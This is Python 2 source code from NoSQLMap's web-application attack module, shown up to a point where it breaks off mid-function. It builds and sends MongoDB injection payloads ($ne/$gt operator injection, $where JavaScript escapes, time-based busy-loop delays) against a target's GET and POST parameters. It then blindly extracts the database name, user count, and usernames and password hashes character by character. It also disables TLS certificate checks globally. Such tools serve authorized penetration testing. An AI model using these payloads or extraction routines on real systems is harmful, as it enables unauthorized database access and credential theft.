#!/usr/bin/python
# NoSQLMap Copyright 2012-2017 NoSQLMap Development team
# See the file 'doc/COPYING' for copying permission


from exception import NoSQLMapException
import urllib
import urllib2
import string
import nsmmongo
import nsmdedup
from sys import version_info
import datetime
import time
import random

# Fix for dealing with self-signed certificates.  This is wrong and highly discouraged, to be revisited in stable branch

if version_info >= (2, 7, 9):
    import ssl
    ssl._create_default_https_context = ssl._create_unverified_context


TEST_NAMES = {
    1: "PHP/ExpressJS != associative array injection",
    2: "$where injection (string escape)",
    3: "$where injection (integer escape)",
    4: "$where injection string escape (single record)",
    5: "$where injection integer escape (single record)",
    6: "This != injection (string escape)",
    7: "This != injection (integer escape)",
    8: "PHP/ExpressJS > Undefined Injection",
    9: "Javascript integer escape time based injection",
    18: "Javascript string escape time based injection",
}


def save_to(savePath, vulnAddrs, possAddrs, strTbAttack,intTbAttack, registry=None):
    fo = open(savePath, "wb")
    fo.write ("Vulnerable URLs:\n")
    fo.write("\n".join(vulnAddrs))
    fo.write("\n\n")
    fo.write("Possibly Vulnerable URLs:\n")
    fo.write("\n".join(possAddrs))
    fo.write("\n")
    fo.write("Timing based attacks:\n")
    
    if strTbAttack == True:
        fo.write("String Attack-Successful\n")
    else:
        fo.write("String Attack-Unsuccessful\n")
    fo.write("\n")
    
    if intTbAttack == True:
        fo.write("Integer attack-Successful\n")
    else:
        fo.write("Integer attack-Unsuccessful\n")
    fo.write("\n")
    if registry is not None and len(registry.entries()) > 0:
        fo.write("Injection point evidence:\n")
        fo.write("\n".join(registry.render_evidence()))
        fo.write("\n")
    fo.close()

def args():
    return [
            ["--injectedParameter", "Parameter to be injected"],
            ["--injectSize", "Size of payload"],
            ["--injectFormat", "1-Alphanumeric, 2-Letters only, 3-Numbers only, 4-Email address"],
            ["--params", "Enter parameters to inject in a comma separated list"],
            ["--doTimeAttack", "Start timing based tests (y/n)"],
            ["--savePath", "output file name"]]

def getApps(webPort,victim,uri,https,verb,requestHeaders, args = None):
    print "Web App Attacks (GET)"
    print "==============="
    global testNum
    global httpMethod
    global uriArray
    httpMethod = "GET"
    testNum = 1
    global vulnAddrs
    vulnAddrs = []
    global possAddrs
    possAddrs = []
    global findingRegistry
    findingRegistry = nsmdedup.FindingRegistry("GET")
    global currentInjectionPoint
    currentInjectionPoint = None
    global dbInfoUriArray
    dbInfoUriArray = None
    appUp = False
    strTbAttack = False
    intTbAttack = False
    global lt24
    lt24 = False
    global str24
    str24 = False
    global int24
    int24 = False

    # Verify app is working.
    print "Checking to see if site at " + str(victim).strip() + ":" + str(webPort).strip() + str(uri).strip() + " is up..."

    if https == "OFF":
        appURL = "http://" + str(victim).strip() + ":" + str(webPort).strip() + str(uri).strip()

    elif https == "ON":
        appURL = "https://" + str(victim).strip() + ":" + str(webPort).strip() + str(uri).strip()
    try:
        req = urllib2.Request(appURL, None, requestHeaders)
        appRespCode = urllib2.urlopen(req).getcode()
        if appRespCode == 200:
            normLength = int(len(getResponseBodyHandlingErrors(req)))
            timeReq = urllib2.urlopen(req)
            start = time.time()
            page = timeReq.read()
            end = time.time()
            timeReq.close()
            timeBase = round((end - start), 3)

            if verb == "ON":
                print "App is up! Got response length of " + str(normLength) + " and response time of " + str(timeBase) + " seconds.  Starting injection test.\n"
            else:
                print "App is up!"
            appUp = True

        else:
            print "Got " + str(appRespCode) + "from the app, check your options."
    except NoSQLMapException,e:
        print e
        print "Looks like the server didn't respond.  Check your options."

    if appUp == True:

        if args == None:
            sizeSelect = True 

            while sizeSelect:
                injectSize = raw_input("Baseline test-Enter random string size: ")
                sizeSelect = not injectSize.isdigit() 
                if sizeSelect:
                    print "Invalid! The size should be an integer."

            format = randInjString(int(injectSize))
        else:
            injectSize = int(args.injectSize)
            format = args.injectFormat

        injectSize = int(injectSize)
        injectString = build_random_string(format, injectSize)

        print "Using " + injectString + " for injection testing.\n"

        # Build a random string and insert; if the app handles input correctly, a random string and injected code should be treated the same.
        if "?" not in appURL:
            print "No URI parameters provided for GET request...Check your options.\n"
            if args == None:
                raw_input("Press enter to continue...")
            return()

        injectionPoints = selectGetInjectionPoints(appURL, args)
        if len(injectionPoints) == 0:
            if args == None:
                raw_input("Press enter to continue...")
            return()

        if args == None:
            doTimeAttack = raw_input("Start timing based tests (y/n)? ")
        else:
            doTimeAttack = args.doTimeAttack or "n"

        for injectionPoint in injectionPoints:
            buildUri(appURL, injectString, args,
                     injectionPositions=[injectionPoint["index"]], silent=True)
            currentInjectionPoint = uriInjectionPoints[0]

            print "\nInjection point: " + currentInjectionPoint["fingerprint"]
            randomUri = uriArray[0]
            print "URI : " + randomUri
            req = urllib2.Request(randomUri, None, requestHeaders)

            if verb == "ON":
                print "Checking random injected parameter HTTP response size using " + randomUri +"...\n"
            else:
                print "Sending random parameter value..."

            responseBody = getResponseBodyHandlingErrors(req)
            randLength = int(len(responseBody))

            print "Got response length of " + str(randLength) + "."
            randNormDelta = abs(normLength - randLength)

            if randNormDelta == 0:
                print "No change in response size injecting a random parameter..\n"
            else:
                print "Random value variance: " + str(randNormDelta) + "\n"

            def run_payload(testNumber, testUri):
                payloadReq = urllib2.Request(testUri, None, requestHeaders)
                errorCheck = errorTest(getResponseBodyHandlingErrors(payloadReq), testNumber)
                if errorCheck == False:
                    injLen = int(len(getResponseBodyHandlingErrors(payloadReq)))
                    checkResult(randLength, injLen, testNumber, verb, None)

            if verb == "ON":
                print "Testing Mongo PHP not equals associative array injection using " + uriArray[1] +"..."
            else:
                print "Test 1: PHP/ExpressJS != associative array injection"
            run_payload(1, uriArray[1])

            print "\n"
            if verb == "ON":
                print "Testing Mongo <2.4 $where all Javascript string escape attack for all records...\n"
                print "Injecting " + uriArray[2]
            else:
                print "Test 2: $where injection (string escape)"
            print uriArray[2]
            run_payload(2, uriArray[2])

            print "\n"
            if verb == "ON":
                print "Testing Mongo <2.4 $where Javascript integer escape attack for all records...\n"
                print "Injecting " + uriArray[3]
            else:
                print "Test 3:  $where injection (integer escape)"
            run_payload(3, uriArray[3])

            print "\n"
            if verb == "ON":
                print "Testing Mongo <2.4 $where all Javascript string escape attack for one record...\n"
                print " Injecting " + uriArray[4]
            else:
                print "Test 4: $where injection string escape (single record)"
            run_payload(4, uriArray[4])

            print "\n"
            if verb == "ON":
                print "Testing Mongo <2.4 $where Javascript integer escape attack for one record...\n"
                print " Injecting " + uriArray[5]
            else:
                print "Test 5: $where injection integer escape (single record)"
            run_payload(5, uriArray[5])

            print "\n"
            if verb == "ON":
                print "Testing Mongo this not equals string escape attack for all records..."
                print " Injecting " + uriArray[6]
            else:
                print "Test 6: This != injection (string escape)"
            run_payload(6, uriArray[6])

            print "\n"
            if verb == "ON":
                print "Testing Mongo this not equals integer escape attack for all records..."
                print " Injecting " + uriArray[7]
            else:
                print "Test 7: This != injection (integer escape)"
            run_payload(7, uriArray[7])

            print "\n"
            if verb == "ON":
                print "Testing  PHP/ExpressJS > undefined attack for all records..."
                print "Injecting " + uriArray[8]
            else:
                print "Test 8: PHP/ExpressJS > Undefined Injection"
            run_payload(8, uriArray[8])

            if doTimeAttack.lower() == "y":
                print "Starting Javascript string escape time based injection..."
                req = urllib2.Request(uriArray[18], None, requestHeaders)
                start = time.time()
                page = getResponseBodyHandlingErrors(req)
                end = time.time()
                strTimeDelta = (int(round((end - start), 3)) - timeBase)
                if strTimeDelta > 25:
                    print "HTTP load time variance was " + str(strTimeDelta) +" seconds! Injection possible."
                    strTbAttack = True
                else:
                    print "HTTP load time variance was only " + str(strTimeDelta) + " seconds.  Injection probably didn't work."

                print "Starting Javascript integer escape time based injection..."
                req = urllib2.Request(uriArray[9], None, requestHeaders)
                start = time.time()
                page = getResponseBodyHandlingErrors(req)
                end = time.time()
                intTimeDelta = (int(round((end - start), 3)) - timeBase)
                if intTimeDelta > 25:
                    print "HTTP load time variance was " + str(intTimeDelta) +" seconds! Injection possible."
                    intTbAttack = True
                else:
                    print "HTTP load time variance was only " + str(intTimeDelta) + " seconds.  Injection probably didn't work."

        vulnAddrs = findingRegistry.representative_urls(nsmdedup.VULNERABLE)
        possAddrs = findingRegistry.representative_urls(nsmdedup.POSSIBLE)

        if lt24 == True:
            if args == None:
                bfInfo = raw_input("MongoDB < 2.4 detected.  Start brute forcing database info (y/n)? ")
            else:
                bfInfo = "n"
                print "MongoDB < 2.4 detected.  Skipping database info brute force in scripted mode."

            if bfInfo.lower() == "y":
                if dbInfoUriArray is not None:
                    uriArray = dbInfoUriArray
                getDBInfo()


        print "\n"
        print "Vulnerable URLs:"
        print "\n".join(vulnAddrs)
        print "\n"
        print "Possibly vulnerable URLs:"
        print"\n".join(possAddrs)
        print "\n"
        print "Timing based attacks:"

        if strTbAttack == True:
            print "String attack-Successful"
        else:
            print "String attack-Unsuccessful"
        if intTbAttack == True:
            print "Integer attack-Successful"
        else:
            print "Integer attack-Unsuccessful"

        if len(findingRegistry.entries()) > 0:
            print "\n"
            print "Injection point evidence:"
            print "\n".join(findingRegistry.render_evidence())

        if args == None:
            fileOut = raw_input("Save results to file (y/n)? ")
        else:
            fileOut = "y" if args.savePath else "n"

        if fileOut.lower() == "y":
            if args == None:
                savePath = raw_input("Enter output file name: ")
            else:
                savePath = args.savePath
            save_to(savePath, vulnAddrs, possAddrs, strTbAttack,intTbAttack, findingRegistry)

    if args == None:
        raw_input("Press enter to continue...")
    return()


def getResponseBodyHandlingErrors(req):
    try:
        responseBody = urllib2.urlopen(req).read()
    except urllib2.HTTPError, err:
        responseBody = err.read()
    
    return responseBody


def postApps(victim,webPort,uri,https,verb,postDataIn,requestHeaders, args = None):
    print "Web App Attacks (POST)"
    print "==============="
    global vulnAddrs
    global httpMethod
    global postData
    global findingRegistry
    global currentInjectionPoint
    global dbInfoUriArray
    httpMethod = "POST"
    postData = postDataIn
    findingRegistry = nsmdedup.FindingRegistry("POST")
    currentInjectionPoint = None
    dbInfoUriArray = None
    vulnAddrs = []
    global possAddrs
    possAddrs = []
    timeVulnsStr = []
    timeVulnsInt = []
    appUp = False
    strTbAttack = False
    intTbAttack = False
    global neDict
    global gtDict
    testNum = 1

    # Verify app is working.
    print "Checking to see if site at " + str(victim) + ":" + str(webPort) + str(uri) + " is up..."

    if https == "OFF":
        appURL = "http://" + str(victim) + ":" + str(webPort) + str(uri)

    elif https == "ON":
        appURL = "https://" + str(victim) + ":" + str(webPort) + str(uri)

    try:
        body = urllib.urlencode(postData)
        req = urllib2.Request(appURL,body, requestHeaders)
        appRespCode = urllib2.urlopen(req).getcode()

        if appRespCode == 200:

            normLength = int(len(getResponseBodyHandlingErrors(req)))
            timeReq = urllib2.urlopen(req)
            start = time.time()
            page = timeReq.read()
            end = time.time()
            timeReq.close()
            timeBase = round((end - start), 3)

            if verb == "ON":
                print "App is up! Got response length of " + str(normLength) + " and response time of " + str(timeBase) + " seconds.  Starting injection test.\n"

            else:
                print "App is up!"
            appUp = True
        else:
            print "Got " + str(appRespCode) + "from the app, check your options."

    except NoSQLMapException,e:
        print e
        print "Looks like the server didn't respond.  Check your options."

    if appUp == True:

        menuItem = 1
        print "List of parameters:"
        for params in postData.keys():
            print str(menuItem) + "-" + params
            menuItem += 1

        try:
            if args == None:
                injIndex = raw_input("Which parameter should we inject? ")
            else:
                injIndex = int(args.injectedParameter)
            injOpt = str(postData.keys()[int(injIndex)-1])
            print "Injecting the " + injOpt + " parameter..."
            currentInjectionPoint = nsmdedup.make_injection_point(
                "POST", appURL, injOpt, "body", 0, int(injIndex) - 1)
            print "Injection point: " + currentInjectionPoint["fingerprint"]
        except NoSQLMapException:
            if args == None:
                raw_input("Something went wrong.  Press enter to return to the main menu...")
            return

        if args == None:
            sizeSelect = True

            while sizeSelect:
                injectSize = raw_input("Baseline test-Enter random string size: ")
                sizeSelect = not injectSize.isdigit()
                if sizeSelect:
                    print "Invalid! The size should be an integer."

            format = randInjString(int(injectSize))
        else:
            injectSize = int(args.injectSize)
            format = args.injectFormat

        injectSize = int(injectSize)
        injectString = build_random_string(format, injectSize)
                
        print "Using " + injectString + " for injection testing.\n"

        # Build a random string and insert; if the app handles input correctly, a random string and injected code should be treated the same.
        # Add error handling for Non-200 HTTP response codes if random strings freak out the app.
        postData.update({injOpt:injectString})
        if verb == "ON":
            print "Checking random injected parameter HTTP response size sending " + str(postData) +"...\n"
        else:
            print "Sending random parameter value..."

        body = urllib.urlencode(postData)
        req = urllib2.Request(appURL,body, requestHeaders)
        randLength = int(len(getResponseBodyHandlingErrors(req)))
        print "Got response length of " + str(randLength) + "."

        randNormDelta = abs(normLength - randLength)

        if randNormDelta == 0:
            print "No change in response size injecting a random parameter..\n"
        else:
            print "Random value variance: " + str(randNormDelta) + "\n"

        # Generate not equals injection
        neDict = postData
        neDict[injOpt + "[$ne]"] = neDict[injOpt]
        del neDict[injOpt]
        body = urllib.urlencode(neDict)
        req = urllib2.Request(appURL,body, requestHeaders)
        if verb == "ON":
            print "Testing Mongo PHP not equals associative array injection using " + str(postData) +"..."

        else:
            print "Test 1: PHP/ExpressJS != associative array injection"

        errorCheck = errorTest(getResponseBodyHandlingErrors(req),testNum)

        if errorCheck == False:
            injLen = int(len(getResponseBodyHandlingErrors(req)))
            checkResult(randLength,injLen,testNum,verb,postData)
            testNum += 1

        else:
            testNum +=1
        print "\n"

        # Delete the extra key
        del postData[injOpt + "[$ne]"]

        # generate $gt injection
        gtDict = postData
        gtDict.update({injOpt:""})
        gtDict[injOpt + "[$gt]"] = gtDict[injOpt]
        del gtDict[injOpt]
        body = urllib.urlencode(gtDict)
        req = urllib2.Request(appURL,body, requestHeaders)
        if verb == "ON":
            print "Testing PHP/ExpressJS >Undefined Injection using " + str(postData) + "..."

        else:
            print "Test 2:  PHP/ExpressJS > Undefined Injection"

        errorCheck = errorTest(getResponseBodyHandlingErrors(req),testNum)

        if errorCheck == False:
            injLen = int(len(getResponseBodyHandlingErrors(req)))
            checkResult(randLength,injLen,testNum,verb,postData)
            testNum += 1

        postData.update({injOpt:"a'; return db.a.find(); var dummy='!"})
        body = urllib.urlencode(postData)
        req = urllib2.Request(appURL,body, requestHeaders)
        if verb == "ON":
            print "Testing Mongo <2.4 $where all Javascript string escape attack for all records...\n"
            print "Injecting " + str(postData)

        else:
            print "Test 3: $where injection (string escape)"

        errorCheck = errorTest(getResponseBodyHandlingErrors(req),testNum)

        if errorCheck == False:
            injLen = int(len(getResponseBodyHandlingErrors(req)))
            checkResult(randLength,injLen,testNum,verb,postData)
            testNum += 1
        else:
            testNum += 1

        print "\n"

        postData.update({injOpt:"1; return db.a.find(); var dummy=1"})
        body = urllib.urlencode(postData)
        req = urllib2.Request(appURL,body, requestHeaders)
        if verb == "ON":
            print "Testing Mongo <2.4 $where Javascript integer escape attack for all records...\n"
            print "Injecting " + str(postData)
        else:
            print "Test 4: $where injection (integer escape)"

        errorCheck = errorTest(getResponseBodyHandlingErrors(req),testNum)

        if errorCheck == False:
            injLen = int(len(getResponseBodyHandlingErrors(req)))
            checkResult(randLength,injLen,testNum,verb,postData)
            testNum += 1
        else:
            testNum += 1
        print "\n"

        # Start a single record attack in case the app expects only one record back
        postData.update({injOpt:"a'; return db.a.findOne(); var dummy='!"})
        body = urllib.urlencode(postData)
        req = urllib2.Request(appURL,body, requestHeaders)
        if verb == "ON":
            print "Testing Mongo <2.4 $where all Javascript string escape attack for one record...\n"
            print " Injecting " + str(postData)

        else:
            print "Test 5: $where injection string escape (single record)"

        errorCheck = errorTest(getResponseBodyHandlingErrors(req),testNum)

        if errorCheck == False:
            injLen = int(len(getResponseBodyHandlingErrors(req)))
            checkResult(randLength,injLen,testNum,verb,postData)
            testNum += 1

        else:
            testNum += 1
        print "\n"

        postData.update({injOpt:"1; return db.a.findOne(); var dummy=1"})
        body = urllib.urlencode(postData)
        req = urllib2.Request(appURL,body, requestHeaders)
        if verb == "ON":
            print "Testing Mongo <2.4 $where Javascript integer escape attack for one record...\n"
            print " Injecting " + str(postData)

        else:
            print "Test 6: $where injection integer escape (single record)"

        errorCheck = errorTest(getResponseBodyHandlingErrors(req),testNum)

        if errorCheck == False:
            injLen = int(len(getResponseBodyHandlingErrors(req)))
            checkResult(randLength,injLen,testNum,verb,postData)
            testNum += 1

        else:
            testNum += 1
        print "\n"

        postData.update({injOpt:"a'; return this.a != '" + injectString + "'; var dummy='!"})
        body = urllib.urlencode(postData)
        req = urllib2.Request(appURL,body, requestHeaders)

        if verb == "ON":
            print "Testing Mongo this not equals string escape attack for all records..."
            print " Injecting " + str(postData)

        else:
            print "Test 7: This != injection (string escape)"

        errorCheck = errorTest(getResponseBodyHandlingErrors(req),testNum)

        if errorCheck == False:
            injLen = int(len(getResponseBodyHandlingErrors(req)))
            checkResult(randLength,injLen,testNum,verb,postData)
            testNum += 1
            print "\n"
        else:
            testNum += 1

        postData.update({injOpt:"1; return this.a != '" + injectString + "'; var dummy=1"})
        body = urllib.urlencode(postData)
        req = urllib2.Request(appURL,body, requestHeaders)

        if verb == "ON":
            print "Testing Mongo this not equals integer escape attack for all records..."
            print " Injecting " + str(postData)
        else:
            print "Test 8:  This != injection (integer escape)"

        errorCheck = errorTest(getResponseBodyHandlingErrors(req),testNum)

        if errorCheck == False:
            injLen = int(len(getResponseBodyHandlingErrors(req)))
            checkResult(randLength,injLen,testNum,verb,postData)
            testNum += 1

        else:
            testNum += 1
        print "\n"

        doTimeAttack = "N"
        if args == None:        
            doTimeAttack = raw_input("Start timing based tests (y/n)? ")
        elif args.doTimeAttack:
            doTimeAttack = args.doTimeAttack

        if doTimeAttack == "y" or doTimeAttack == "Y":
            print "Starting Javascript string escape time based injection..."
            postData.update({injOpt:"a'; var date = new Date(); var curDate = null; do { curDate = new Date(); } while((Math.abs(curDate.getTime()-date.getTime()))/1000 < 10); return true; var dummy='a"})
            body = urllib.urlencode(postData)
            conn = urllib2.urlopen(req,body)
            start = time.time()
            page = conn.read()
            end = time.time()
            conn.close()
            print str(end)
            print str(start)
            strTimeDelta = (int(round((end - start), 3)) - timeBase)
            #print str(strTimeDelta)
            if strTimeDelta > 25:
                print "HTTP load time variance was " + str(strTimeDelta) +"  seconds! Injection possible."
                strTbAttack = True

            else:
                print "HTTP load time variance was only " + str(strTimeDelta) + " seconds.  Injection probably didn't work."
                strTbAttack = False

            print "Starting Javascript integer escape time based injection..."

            postData.update({injOpt:"1; var date = new Date(); var curDate = null; do { curDate = new Date(); } while((Math.abs(date.getTime()-curDate.getTime()))/1000 < 10); return; var dummy=1"})
            body = urllib.urlencode(postData)
            start = time.time()
            conn = urllib2.urlopen(req,body)
            page = conn.read()
            end = time.time()
            conn.close()
            print str(end)
            print str(start)
            intTimeDelta = ((end-start) - timeBase)
            #print str(strTimeDelta)
            if intTimeDelta > 25:
                print "HTTP load time variance was " + str(intTimeDelta) +" seconds! Injection possible."
                intTbAttack = True

            else:
                print "HTTP load time variance was only " + str(intTimeDelta) + " seconds.  Injection probably didn't work."
                intTbAttack = False

        vulnAddrs = findingRegistry.representative_urls(nsmdedup.VULNERABLE)
        possAddrs = findingRegistry.representative_urls(nsmdedup.POSSIBLE)

        print "\n"
        print "Exploitable requests:"
        print "\n".join(vulnAddrs)
        print "\n"
        print "Possibly vulnerable requests:"
        print"\n".join(possAddrs)
        print "\n"
        print "Timing based attacks:"

        if strTbAttack == True:
            print "String attack-Successful"
        else:
            print "String attack-Unsuccessful"
        if intTbAttack == True:
            print "Integer attack-Successful"
        else:
            print "Integer attack-Unsuccessful"

        if len(findingRegistry.entries()) > 0:
            print "\n"
            print "Injection point evidence:"
            print "\n".join(findingRegistry.render_evidence())

        if args == None:
            fileOut = raw_input("Save results to file (y/n)? ")
        else:
            fileOut = "y" if args.savePath else "n"

        if fileOut.lower() == "y":
            if args == None:
                savePath = raw_input("Enter output file name: ")
            else:
                savePath = args.savePath
            save_to(savePath, vulnAddrs, possAddrs, strTbAttack,intTbAttack, findingRegistry)
    if args == None:
        raw_input("Press enter to continue...")
    return()


def request_for_test(testNum, postData=None):
    if httpMethod == "GET":
        return uriArray[testNum]

    if testNum == 1 and "neDict" in globals():
        return str(neDict)
    if testNum == 2 and "gtDict" in globals():
        return str(gtDict)
    if postData is not None:
        return str(postData)
    if "postData" in globals():
        return str(globals()["postData"])
    return ""


def record_finding(status, testNum, verb, postData=None, response_size=None,
                   base_size=None, detail=None):
    global currentInjectionPoint
    global findingRegistry
    global dbInfoUriArray

    if currentInjectionPoint is None or findingRegistry is None:
        request = request_for_test(testNum, postData)
        if status == nsmdedup.VULNERABLE and "vulnAddrs" in globals():
            vulnAddrs.append(request)
        elif "possAddrs" in globals():
            possAddrs.append(request)
        return

    request = request_for_test(testNum, postData)
    findingRegistry.add(
        currentInjectionPoint,
        status,
        request,
        test=testNum,
        test_name=TEST_NAMES.get(testNum),
        payload=request,
        response_size=response_size,
        base_size=base_size,
        detail=detail,
    )

    if httpMethod == "GET" and testNum in (3, 5) and dbInfoUriArray is None:
        dbInfoUriArray = list(uriArray)


def errorTest (errorCheck,testNum):
    if errorCheck.find('ReferenceError') != -1 or errorCheck.find('SyntaxError') != -1 or errorCheck.find('ILLEGAL') != -1:
        print "Injection returned a MongoDB Error.  Injection may be possible."
        record_finding(nsmdedup.POSSIBLE, testNum, None, detail="MongoDB error in response")
        return True
    else:
        return False



def checkResult(baseSize,respSize,testNum,verb,postData):
    global lt24
    global str24
    global int24

    delta = abs(respSize - baseSize)
    if (delta >= 100) and (respSize != 0) :
        if verb == "ON":
            print "Response varied " + str(delta) + " bytes from random parameter value! Injection works!"
        else:
            print "Successful injection!"

        record_finding(nsmdedup.VULNERABLE, testNum, verb, postData,
                       response_size=respSize, base_size=baseSize)

        if testNum == 3 or testNum == 5:
            lt24 = True
            str24 = True

        elif testNum == 4 or testNum == 6:
            lt24 = True
            int24 = True
        return

    elif (delta > 0) and (delta < 100) and (respSize != 0) :
        if verb == "ON":
            print "Response variance was only " + str(delta) + " bytes. Injection might have worked but difference is too small to be certain. "
        else:
            print "Possible injection."

        record_finding(nsmdedup.POSSIBLE, testNum, verb, postData,
                       response_size=respSize, base_size=baseSize)
        return

    elif (delta == 0):
        if verb == "ON":
            print "Random string response size and not equals injection were the same. Injection did not work."
        else:
            print "Injection failed."
        return

    else:
        if verb == "ON":
            print "Injected response was smaller than random response.  Injection may have worked but requires verification."
        else:
            print "Possible injection."
        record_finding(nsmdedup.POSSIBLE, testNum, verb, postData,
                       response_size=respSize, base_size=baseSize)
        return


def randInjString(size):
    print "What format should the random string take?"
    print "1-Alphanumeric"
    print "2-Letters only"
    print "3-Numbers only"
    print "4-Email address"

    while True:
        format = raw_input("Select an option: ")
        if format not in ["1", "2", "3", "4"]:
            print "Invalid selection."
        else:
            break
    return format

def build_random_string(format, size):
    if format == "1":
        chars = string.ascii_letters + string.digits
        return ''.join(random.choice(chars) for x in range(size))

    elif format == "2":
        chars = string.ascii_letters
        return ''.join(random.choice(chars) for x in range(size))

    elif format == "3":
        chars = string.digits
        return ''.join(random.choice(chars) for x in range(size))

    else: # format == "4":
        chars = string.ascii_letters + string.digits
        return ''.join(random.choice(chars) for x in range(size)) + '@' + ''.join(random.choice(chars) for x in range(size)) + '.com'

def selectGetInjectionPoints(origUri, args=None):
    base, parameters = nsmdedup.parse_url_parameters(origUri)
    if len(parameters) == 0:
        print "No URI parameters provided for GET request...Check your options.\n"
        return []

    print "List of parameters:"
    for index, parameter in enumerate(parameters):
        label = parameter["name"]
        duplicates = len([item for item in parameters if item["name"] == parameter["name"]])
        if duplicates > 1:
            label += "#" + str(parameter["occurrence"])
        print str(index + 1) + "-" + label

    if args == None:
        injIndex = raw_input("Enter parameters to inject in a comma separated list:  ")
    else:
        injIndex = args.params

    if injIndex is None or str(injIndex).strip() == "":
        selected = range(len(parameters))
    else:
        selected = []
        try:
            for item in str(injIndex).split(","):
                index = int(item.strip()) - 1
                if index < 0 or index >= len(parameters):
                    raise ValueError
                if index not in selected:
                    selected.append(index)
        except ValueError:
            print "Invalid parameter selection.  Check your options."
            return []

    if len(selected) == 0:
        return []

    for index in selected:
        print "Injecting the " + parameters[index]["name"] + " parameter..."

    return [parameters[index] for index in selected]


def buildUri(origUri, randValue, args=None, injectionPositions=None, silent=False):
    global uriArray
    global uriInjectionPoints
    uriArray = ["","","","","","","","","","","","","","","","","","",""]
    uriInjectionPoints = []

    base, parameters = nsmdedup.parse_url_parameters(origUri)
    if len(parameters) == 0:
        if not silent:
            print "No URI parameters provided for GET request...Check your options.\n"
        return

    if injectionPositions is None:
        points = selectGetInjectionPoints(origUri, args)
        if len(points) == 0:
            return
        injectionPositions = [point["index"] for point in points]
    else:
        if not silent:
            print "List of parameters:"
            for index, parameter in enumerate(parameters):
                print str(index + 1) + "-" + parameter["name"]
            for position in injectionPositions:
                print "Injecting the " + parameters[position]["name"] + " parameter..."

    selected = []
    for position in injectionPositions:
        if position < 0 or position >= len(parameters):
            continue
        selected.append(position)
        parameter = parameters[position]
        uriInjectionPoints.append(nsmdedup.make_injection_point(
            "GET", base, parameter["name"], parameter["location"],
            parameter["occurrence"], position))

    if len(selected) == 0:
        return

    for position, parameter in enumerate(parameters):
        paramName = parameter["raw_name"]
        paramValue = parameter["raw_value"]

        if position in selected:
            uriArray[0] += paramName + "=" + randValue + "&"
            uriArray[1] += paramName + "[$ne]=" + randValue + "&"
            uriArray[2] += paramName + "=a'; return db.a.find(); var dummy='!" + "&"
            uriArray[3] += paramName + "=1; return db.a.find(); var dummy=1" + "&"
            uriArray[4] += paramName + "=a'; return db.a.findOne(); var dummy='!" + "&"
            uriArray[5] += paramName + "=1; return db.a.findOne(); var dummy=1" + "&"
            uriArray[6] += paramName + "=a'; return this.a != '" + randValue + "'; var dummy='!" + "&"
            uriArray[7] += paramName + "=1; return this.a !=" + randValue + "; var dummy=1" + "&"
            uriArray[8] += paramName + "[$gt]=&"
            uriArray[9] += paramName + "=1; var date = new Date(); var curDate = null; do { curDate = new Date(); } while((Math.abs(date.getTime()-curDate.getTime()))/1000 < 10); return; var dummy=1" + "&"
            uriArray[10] += paramName + "=a\"; return db.a.find(); var dummy='!" + "&"
            uriArray[11] += paramName + "=a\"; return this.a != '" + randValue + "'; var dummy='!" + "&"
            uriArray[12] += paramName + "=a\"; return db.a.findOne(); var dummy=\"!" + "&"
            uriArray[13] += paramName + "=a\"; var date = new Date(); var curDate = null; do { curDate = new Date(); } while((Math.abs(date.getTime()-curDate.getTime()))/1000 < 10); return; var dummy=\"!" + "&"
            uriArray[14] += paramName + "a'; return true; var dum='a"
            uriArray[15] += paramName + "1; return true; var dum=2"
            #Add values that can be manipulated for database attacks
            uriArray[16] += paramName + "=a\'; ---"
            uriArray[17] += paramName + "=1; if ---"
            uriArray[18] += paramName + "=a'; var date = new Date(); var curDate = null; do { curDate = new Date(); } while((Math.abs(date.getTime()-curDate.getTime()))/1000 < 10); return; var dummy='!" + "&"

        else:
            for index in range(19):
                uriArray[index] += paramName + "=" + paramValue + "&"

    #Clip the extra & off the end of the URL
    for index in range(19):
        uriArray[index] = base + "?" + urllib.quote_plus(uriArray[index][:-1])

    return uriArray[0]


def getDBInfo():
    curLen = 0
    nameLen = 0
    gotFullDb = False
    gotNameLen = False
    gotDbName = False
    gotColLen = False
    gotColName = False
    gotUserCnt = False
    finUser = False
    dbName = ""
    charCounter = 0
    nameCounter = 0
    usrCount = 0
    retrUsers = 0
    users = []
    hashes = []
    crackHash = ""

    chars = string.ascii_letters + string.digits
    print "Getting baseline True query return size..."
    trueUri = uriArray[16].replace("---","return true; var dummy ='!" + "&")
    #print "Debug " + str(trueUri)
    req = urllib2.Request(trueUri, None, requestHeaders)
    baseLen = int(len(getResponseBodyHandlingErrors(req)))
    print "Got baseline true query length of " + str(baseLen)

    print "Calculating DB name length..."

    while gotNameLen == False:
        calcUri = uriArray[16].replace("---","var curdb = db.getName(); if (curdb.length ==" + str(curLen) + ") {return true;} var dum='a" + "&")
        #print "Debug: " + calcUri
        req = urllib2.Request(calcUri, None, requestHeaders)
        lenUri = int(len(getResponseBodyHandlingErrors(req)))
        #print "Debug length: " + str(lenUri)

        if lenUri == baseLen:
            print "Got database name length of " + str(curLen) + " characters."
            gotNameLen = True

        else:
            curLen += 1

    print "Database Name: ",
    while gotDbName == False:
        charUri = uriArray[16].replace("---","var curdb = db.getName(); if (curdb.charAt(" + str(nameCounter) + ") == '"+ chars[charCounter] + "') { return true; } var dum='a" + "&")

        req = urllib2.Request(charUri, None, requestHeaders)
        lenUri = int(len(getResponseBodyHandlingErrors(req)))

        if lenUri == baseLen:
            dbName = dbName + chars[charCounter]
            print chars[charCounter],
            nameCounter += 1
            charCounter = 0

            if nameCounter == curLen:
                gotDbName = True


        else:
            charCounter += 1
    print "\n"

    getUserInf = raw_input("Get database users and password hashes (y/n)? ")

    if getUserInf.lower() == "y":
        charCounter = 0
        nameCounter = 0
        # find the total number of users on the database
        while gotUserCnt == False:
            usrCntUri = uriArray[16].replace("---","var usrcnt = db.system.users.count(); if (usrcnt == " + str(usrCount) + ") { return true; } var dum='a")

            req = urllib2.Request(usrCntUri, None, requestHeaders)
            lenUri = int(len(getResponseBodyHandlingErrors(req)))

            if lenUri == baseLen:
                print "Found " + str(usrCount) + " user(s)."
                gotUserCnt = True

            else:
                usrCount += 1

        usrChars = 0  # total number of characters in username
        charCounterUsr = 0 # position in the character array-Username
        rightCharsUsr = 0 # number of correct characters-Username
        rightCharsHash = 0 # number of correct characters-hash
        charCounterHash = 0 # position in the character array-hash
        username = ""
        pwdHash = ""
        charCountUsr = False
        query = "{}"

        while retrUsers < usrCount:
            if retrUsers == 0:
                while charCountUsr == False:
                    # different query to get the first user vs. others
                    usrUri = uriArray[16].replace("---","var usr = db.system.users.findOne(); if (usr.user.length == " + str(usrChars) + ") { return true; } var dum='a" + "&")

